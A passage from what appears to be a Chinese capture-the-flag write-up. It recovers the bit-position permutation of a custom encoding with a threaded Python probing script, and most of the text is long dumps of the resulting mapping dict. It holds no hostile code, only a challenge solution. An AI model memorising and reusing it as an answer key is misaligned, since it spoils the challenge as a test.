: 
521
, 
548
: 
707
, 
549
: 
345
, 
550
: 
651
, 
551
: 
44
, 
554
: 
543
, 
555
: 
369
, 
556
: 
160
, 
557
: 
95
, 
558
: 
55
, 
559
: 
588
, 
562
: 
404
, 
563
: 
704
, 
564
: 
6
, 
565
: 
338
, 
566
: 
282
, 
567
: 
87
, 
570
: 
355
, 
571
: 
568
, 
572
: 
266
, 
573
: 
326
, 
574
: 
420
, 
575
: 
436
, 
578
: 
342
, 
579
: 
371
, 
580
: 
493
, 
581
: 
207
, 
582
: 
745
, 
583
: 
37
, 
586
: 
294
, 
587
: 
381
, 
588
: 
327
, 
589
: 
741
, 
590
: 
699
, 
591
: 
531
, 
594
: 
753
, 
595
: 
711
, 
596
: 
253
, 
597
: 
518
, 
598
: 
264
, 
599
: 
51
, 
602
: 
666
, 
603
: 
609
, 
604
: 
606
, 
605
: 
1
, 
606
: 
154
, 
607
: 
260
, 
610
: 
141
, 
611
: 
561
, 
612
: 
159
, 
613
: 
11
, 
614
: 
351
, 
615
: 
53
, 
618
: 
198
, 
619
: 
429
, 
620
: 
759
, 
621
: 
456
, 
622
: 
164
, 
623
: 
445
, 
626
: 
190
, 
627
: 
644
, 
628
: 
378
, 
629
: 
172
, 
630
: 
195
, 
631
: 
32
, 
634
: 
541
, 
635
: 
74
, 
636
: 
373
, 
637
: 
509
, 
638
: 
643
, 
639
: 
309
, 
642
: 
702
, 
643
: 
417
, 
644
: 
230
, 
645
: 
727
, 
646
: 
33
, 
647
: 
614
, 
650
: 
64
, 
651
: 
670
, 
652
: 
395
, 
653
: 
171
, 
654
: 
183
, 
655
: 
292
, 
658
: 
642
, 
659
: 
180
, 
660
: 
534
, 
661
: 
535
, 
662
: 
661
, 
663
: 
603
, 
666
: 
571
, 
667
: 
634
, 
668
: 
236
, 
669
: 
189
, 
670
: 
124
, 
671
: 
516
, 
674
: 
464
, 
675
: 
298
, 
676
: 
47
, 
677
: 
178
, 
678
: 
411
, 
679
: 
360
, 
682
: 
402
, 
683
: 
700
, 
684
: 
186
, 
685
: 
65
, 
686
: 
590
, 
687
: 
206
, 
690
: 
324
, 
691
: 
163
, 
692
: 
341
, 
693
: 
452
, 
694
: 
161
, 
695
: 
482
, 
698
: 
613
, 
699
: 
396
, 
700
: 
472
, 
701
: 
548
, 
702
: 
26
, 
703
: 
483
, 
706
: 
333
, 
707
: 
103
, 
708
: 
194
, 
709
: 
38
, 
710
: 
219
, 
711
: 
520
, 
714
: 
532
, 
715
: 
557
, 
716
: 
363
, 
717
: 
272
, 
718
: 
357
, 
719
: 
470
, 
722
: 
387
, 
723
: 
356
, 
724
: 
80
, 
725
: 
225
, 
726
: 
320
, 
727
: 
602
, 
730
: 
426
, 
731
: 
361
, 
732
: 
315
, 
733
: 
297
, 
734
: 
216
, 
735
: 
302
, 
738
: 
668
, 
739
: 
577
, 
740
: 
118
, 
741
: 
139
, 
742
: 
350
, 
743
: 
267
, 
746
: 
486
, 
747
: 
490
, 
748
: 
177
, 
749
: 
86
, 
750
: 
117
, 
751
: 
607
, 
754
: 
459
, 
755
: 
761
, 
756
: 
242
, 
757
: 
68
, 
758
: 
475
, 
759
: 
394
, 
762
: 
467
, 
763
: 
580
, 
764
: 
328
, 
765
: 
62
, 
766
: 
733
, 
767
: 
143
}

 send 
=
 '9'
 *
 96

 encode_base 
=
 get_encode_string(send)

 chars_to_check 
=
 [
'y'
]

 tasks 
=
 []

 with
 ThreadPoolExecutor() 
as
 executor:

 for
 i 
in
 range
(
96
):

 for
 char 
in
 chars_to_check:

 tasks.append(executor.submit(process_single_character, i, char, encode_base))

 for
 task 
in
 tasks:

 key, value 
=
 task.result()

 change_map[key] 
=
 value

 print
(change_map)
```

这回跑的很快，一下就出了，这就是最终的映射表
下面只需要提取出 Check in with 后面跟着的密文并根据这个映射关系还原回去即可

```
change_map 
=
 {
2
: 
523
, 
3
: 
100
, 
4
: 
295
, 
5
: 
435
, 
6
: 
168
, 
7
: 
199
, 
10
: 
310
, 
11
: 
744
, 
12
: 
127
, 
13
: 
254
, 
14
: 
623
, 
15
: 
221
, 
18
: 
625
, 
19
: 
316
, 
20
: 
731
, 
21
: 
635
, 
22
: 
718
, 
23
: 
229
, 
26
: 
438
, 
27
: 
12
, 
28
: 
99
, 
29
: 
503
, 
30
: 
136
, 
31
: 
204
, 
34
: 
241
, 
35
: 
526
, 
36
: 
621
, 
37
: 
450
, 
38
: 
491
, 
39
: 
24
, 
42
: 
734
, 
43
: 
125
, 
44
: 
719
, 
45
: 
406
, 
46
: 
209
, 
47
: 
458
, 
50
: 
519
, 
51
: 
263
, 
52
: 
504
, 
53
: 
403
, 
54
: 
22
, 
55
: 
142
, 
58
: 
400
, 
59
: 
274
, 
60
: 
547
, 
61
: 
657
, 
62
: 
611
, 
63
: 
107
, 
66
: 
559
, 
67
: 
697
, 
68
: 
228
, 
69
: 
660
, 
70
: 
545
, 
71
: 
757
, 
74
: 
477
, 
75
: 
665
, 
76
: 
307
, 
77
: 
448
, 
78
: 
662
, 
79
: 
566
, 
82
: 
466
, 
83
: 
462
, 
84
: 
645
, 
85
: 
451
, 
86
: 
215
, 
87
: 
317
, 
90
: 
285
, 
91
: 
716
, 
92
: 
601
, 
93
: 
106
, 
94
: 
646
, 
95
: 
712
, 
98
: 
126
, 
99
: 
232
, 
100
: 
380
, 
101
: 
622
, 
102
: 
364
, 
103
: 
677
, 
106
: 
405
, 
107
: 
641
, 
108
: 
460
, 
109
: 
654
, 
110
: 
203
, 
111
: 
84
, 
114
: 
537
, 
115
: 
683
, 
116
: 
674
, 
117
: 
492
, 
118
: 
498
, 
119
: 
372
, 
122
: 
546
, 
123
: 
167
, 
124
: 
256
, 
125
: 
50
, 
126
: 
760
, 
127
: 
386
, 
130
: 
515
, 
131
: 
181
, 
132
: 
570
, 
133
: 
284
, 
134
: 
721
, 
135
: 
587
, 
138
: 
246
, 
139
: 
581
, 
140
: 
379
, 
141
: 
346
, 
142
: 
123
, 
143
: 
722
, 
146
: 
725
, 
147
: 
694
, 
148
: 
767
, 
149
: 
499
, 
150
: 
440
, 
151
: 
447
, 
154
: 
705
, 
155
: 
575
, 
156
: 
425
, 
157
: 
608
, 
158
: 
583
, 
159
: 
512
, 
162
: 
755
, 
163
: 
663
, 
164
: 
507
, 
165
: 
399
, 
166
: 
698
, 
167
: 
337
, 
170
: 
624
, 
171
: 
382
, 
172
: 
648
, 
173
: 
299
, 
174
: 
439
, 
175
: 
329
, 
178
: 
29
, 
179
: 
210
, 
180
: 
538
, 
181
: 
140
, 
182
: 
673
, 
183
: 
388
, 
186
: 
738
, 
187
: 
113
, 
188
: 
314
, 
189
: 
325
, 
190
: 
69
, 
191
: 
112
, 
194
: 
555
, 
195
: 
289
, 
196
: 
432
, 
197
: 
656
, 
198
: 
765
, 
199
: 
81
, 
202
: 
149
, 
203
: 
111
, 
204
: 
85
, 
205
: 
610
, 
206
: 
170
, 
207
: 
586
, 
210
: 
390
, 
211
: 
710
, 
212
: 
281
, 
213
: 
630
, 
214
: 
480
, 
215
: 
419
, 
218
: 
352
, 
219
: 
476
, 
220
: 
293
, 
221
: 
527
, 
222
: 
593
, 
223
: 
0
, 
226
: 
375
, 
227
: 
8
, 
228
: 
133
, 
229
: 
166
, 
230
: 
83
, 
231
: 
354
, 
234
: 
344
, 
235
: 
313
, 
236
: 
334
, 
237
: 
528
, 
238
: 
758
, 
239
: 
303
, 
242
: 
530
, 
243
: 
259
, 
244
: 
746
, 
245
: 
268
, 
246
: 
248
, 
247
: 
560
, 
250
: 
7
, 
251
: 
487
, 
252
: 
224
, 
253
: 
669
, 
254
: 
185
, 
255
: 
54
, 
258
: 
150
, 
259
: 
214
, 
260
: 
61
, 
261
: 
474
, 
262
: 
495
, 
263
: 
98
, 
266
: 
453
, 
267
: 
157
, 
268
: 
728
, 
269
: 
412
, 
270
: 
227
, 
271
: 
176
, 
274
: 
497
, 
275
: 
152
, 
276
: 
465
, 
277
: 
679
, 
278
: 
153
, 
279
: 
252
, 
282
: 
218
, 
283
: 
340
, 
284
: 
544
, 
285
: 
280
, 
286
: 
619
, 
287
: 
286
, 
290
: 
455
, 
291
: 
270
, 
292
: 
217
, 
293
: 
549
, 
294
: 
233
, 
295
: 
724
, 
298
: 
269
, 
299
: 
261
, 
300
: 
249
, 
301
: 
751
, 
302
: 
58
, 
303
: 
428
, 
306
: 
67
, 
307
: 
165
, 
308
: 
31
, 
309
: 
79
, 
310
: 
739
, 
311
: 
119
, 
314
: 
179
, 
315
: 
162
, 
316
: 
671
, 
317
: 
374
, 
318
: 
109
, 
319
: 
290
, 
322
: 
187
, 
323
: 
481
, 
324
: 
208
, 
325
: 
732
, 
326
: 
243
, 
327
: 
554
, 
330
: 
640
, 
331
: 
43
, 
332
: 
689
, 
333
: 
578
, 
334
: 
16
, 
335
: 
597
, 
338
: 
196
, 
339
: 
514
, 
340
: 
147
, 
341
: 
444
, 
342
: 
305
, 
343
: 
300
, 
346
: 
684
, 
347
: 
740
, 
348
: 
693
, 
349
: 
754
, 
350
: 
23
, 
351
: 
258
, 
354
: 
132
, 
355
: 
421
, 
356
: 
257
, 
357
: 
717
, 
358
: 
101
, 
359
: 
398
, 
362
: 
34
, 
363
: 
40
, 
364
: 
359
, 
365
: 
637
, 
366
: 
250
, 
367
: 
56
, 
370
: 
182
, 
371
: 
720
, 
372
: 
667
, 
373
: 
353
, 
374
: 
423
, 
375
: 
573
, 
378
: 
41
, 
379
: 
626
, 
380
: 
197
, 
381
: 
91
, 
382
: 
30
, 
383
: 
5
, 
386
: 
639
, 
387
: 
469
, 
388
: 
35
, 
389
: 
726
, 
390
: 
427
, 
391
: 
752
, 
394
: 
478
, 
395
: 
122
, 
396
: 
251
, 
397
: 
558
, 
398
: 
595
, 
399
: 
664
, 
402
: 
612
, 
403
: 
213
, 
404
: 
484
, 
405
: 
418
, 
406
: 
102
, 
407
: 
201
, 
410
: 
628
, 
411
: 
692
, 
412
: 
743
, 
413
: 
308
, 
414
: 
696
, 
415
: 
540
, 
418
: 
552
, 
419
: 
19
, 
420
: 
496
, 
421
: 
370
, 
422
: 
510
, 
423
: 
502
, 
426
: 
681
, 
427
: 
407
, 
428
: 
762
, 
429
: 
20
, 
430
: 
632
, 
431
: 
501
, 
434
: 
279
, 
435
: 
4
, 
436
: 
584
, 
437
: 
574
, 
438
: 
708
, 
439
: 
3
, 
442
: 
414
, 
443
: 
415
, 
444
: 
383
, 
445
: 
175
, 
446
: 
321
, 
447
: 
238
, 
450
: 
454
, 
451
: 
319
, 
452
: 
599
, 
453
: 
88
, 
454
: 
335
, 
455
: 
457
, 
458
: 
659
, 
459
: 
763
, 
460
: 
339
, 
461
: 
617
, 
462
: 
709
, 
463
: 
649
, 
466
: 
713
, 
467
: 
500
, 
468
: 
627
, 
469
: 
28
, 
470
: 
331
, 
471
: 
650
, 
474
: 
506
, 
475
: 
311
, 
476
: 
244
, 
477
: 
46
, 
478
: 
173
, 
479
: 
756
, 
482
: 
655
, 
483
: 
385
, 
484
: 
620
, 
485
: 
567
, 
486
: 
156
, 
487
: 
146
, 
490
: 
690
, 
491
: 
222
, 
492
: 
585
, 
493
: 
471
, 
494
: 
589
, 
495
: 
231
, 
498
: 
193
, 
499
: 
488
, 
500
: 
130
, 
501
: 
695
, 
502
: 
636
, 
503
: 
144
, 
506
: 
220
, 
507
: 
750
, 
508
: 
348
, 
509
: 
73
, 
510
: 
592
, 
511
: 
748
, 
514
: 
389
, 
515
: 
205
, 
516
: 
17
, 
517
: 
392
, 
518
: 
192
, 
519
: 
672
, 
522
: 
212
, 
523
: 
202
, 
524
: 
48
, 
525
: 
511
, 
526
: 
129
, 
527
: 
539
, 
530
: 
191
, 
531
: 
10
, 
532
: 
151
, 
533
: 
449
, 
534
: 
108
, 
535
: 
358
, 
538
: 
145
, 
539
: 
430
, 
540
: 
72
, 
541
: 
652
, 
542
: 
391
, 
543
: 
60
, 
546
: 
336
, 
547
: 
521
, 
548
: 
707
, 
549
: 
345
, 
550
: 
651
, 
551
: 
44
, 
554
: 
543
, 
555
: 
369
, 
556
: 
160
, 
557
: 
95
, 
558
: 
55
, 
559
: 
588
, 
562
: 
404
, 
563
: 
704
, 
564
: 
6
, 
565
: 
338
, 
566
: 
282
, 
567
: 
87
, 
570
: 
355
, 
571
: 
568
, 
572
: 
266
, 
573
: 
326
, 
574
: 
420
, 
575
: 
436
, 
578
: 
342
, 
579
: 
371
, 
580
: 
493
, 
581
: 
207
, 
582
: 
745
, 
583
: 
37
, 
586
: 
294
, 
587
: 
381
, 
588
: 
327
, 
589
: 
741
, 
590
: 
699
, 
591
: 
531
, 
594
: 
753
, 
595
: 
711
, 
596
: 
253
, 
597
: 
518
, 
598
: 
264
, 
599
: 
51
, 
602
: 
666
, 
603
: 
609
, 
604
: 
606
, 
605
: 
1
, 
606
: 
154
, 
607
: 
260
, 
610
: 
141
, 
611
: 
561
, 
612
: 
159
, 
613
: 
11
, 
614
: 
351
, 
615
: 
53
, 
618
: 
198
, 
619
: 
429
, 
620
: 
759
, 
621
: 
456
, 
622
: 
164
, 
623
: 
445
, 
626
: 
190
, 
627
: 
644
, 
628
: 
378
, 
629
: 
172
, 
630
: 
195
, 
631
: 
32
, 
634
: 
541
, 
635
: 
74
, 
636
: 
373
, 
637
: 
509
, 
638
: 
643
, 
639
: 
309
, 
642
: 
702
, 
643
: 
417
, 
644
: 
230
, 
645
: 
727
, 
646
: 
33
, 
647
: 
614
, 
650
: 
64
, 
651
: 
670
, 
652
: 
395
, 
653
: 
171
, 
654
: 
183
, 
655
: 
292
, 
658
: 
642
, 
659
: 
180
, 
660
: 
534
, 
661
: 
535
, 
662
: 
661
, 
663
: 
603
, 
666
: 
571
, 
667
: 
634
, 
668
: 
236
, 
669
: 
189
, 
670
: 
124
, 
671
: 
516
, 
674
: 
464
, 
675
: 
298
, 
676
: 
47
, 
677
: 
178
, 
678
: 
411
, 
679
: 
360
, 
682
: 
402
, 
683
: 
700
, 
684
: 
186
, 
685
: 
65
, 
686
: 
590
, 
687
: 
206
, 
690
: 
324
, 
691
: 
163
, 
692
: 
341
, 
693
: 
452
, 
694
: 
161
, 
695
: 
482
, 
698
: 
613
, 
699
: 
396
, 
700
: 
472
, 
701
: 
548
, 
702
: 
26
, 
703
: 
483
, 
706
: 
333
, 
707
: 
103
, 
708
: 
194
, 
709
: 
38
, 
710
: 
219
, 
711
: 
520
, 
714
: 
532
, 
715
: 
557
, 
716
: 
363
, 
717
: 
272
, 
718
: 
357
, 
719
: 
470
, 
722
: 
387
, 
723
: 
356
, 
724
: 
80
, 
725
: 
225
, 
726
: 
320
, 
727
: 
602
, 
730
: 
426
, 
731
: 
361
, 
732
: 
315
, 
733
: 
297
, 
734
: 
216
, 
735
: 
302
, 
738
: 
668
, 
739
: 
577
, 
740
: 
118
, 
741
: 
139
, 
742
: 
350
, 
743
: 
267
, 
746
: 
486
, 
747
: 
490
, 
748
: 
177
, 
749
: 
86
, 
750
: 
117
, 
751
: 
607
, 
754
: 
459
, 
755
: 
761
, 
756
: 
242
, 
757
: 
68
, 
758
: 
475
, 
759
: 
394
, 
762
: 
467
, 
763
: 
580
, 
764
: 
328
, 
765
: 
62
, 
766
: 
733
, 
767
: 
143
, 
1
: 
443
, 
9
: 
70
, 
17
: 
723
, 
25
: 
82
, 
33
: 
647
, 
41
: 
78
, 
49
: 
277
, 
57
: 
49
, 
65
: 
45
, 
73
: 
685
, 
81
: 
563
, 
89
: 
413
, 
97
: 
247
, 
105
: 
729
, 
113
: 
39
, 
121
: 
576
, 
129
: 
517
, 
137
: 
318
, 
145
: 
362
, 
153
: 
104
, 
161
: 
598
, 
169
: 
687
, 
177
: 
239
, 
185
: 
283
, 
193
: 
749
, 
201
: 
605
, 
209
: 
63
, 
217
: 
347
, 
225
: 
366
, 
233
: 
691
, 
241
: 
508
, 
249
: 
489
, 
257
: 
529
, 
265
: 
105
, 
273
: 
633
, 
281
: 
524
, 
289
: 
446
, 
297
: 
736
, 
305
: 
686
, 
313
: 
365
, 
321
: 
409
, 
329
: 
15
, 
337
: 
463
, 
345
: 
343
, 
353
: 
433
, 
361
: 
332
, 
369
: 
96
, 
377
: 
121
, 
385
: 
169
, 
393
: 
349
, 
401
: 
368
, 
409
: 
680
, 
417
: 
393
, 
425
: 
188
, 
433
: 
278
, 
441
: 
682
, 
449
: 
410
, 
457
: 
735
, 
465
: 
18
, 
473
: 
138
, 
481
: 
522
, 
489
: 
174
, 
497
: 
255
, 
505
: 
200
, 
513
: 
291
, 
521
: 
271
, 
529
: 
21
, 
537
: 
76
, 
545
: 
579
, 
553
: 
9
, 
561
: 
94
, 
569
: 
134
, 
577
: 
441
, 
585
: 
137
, 
593
:
```
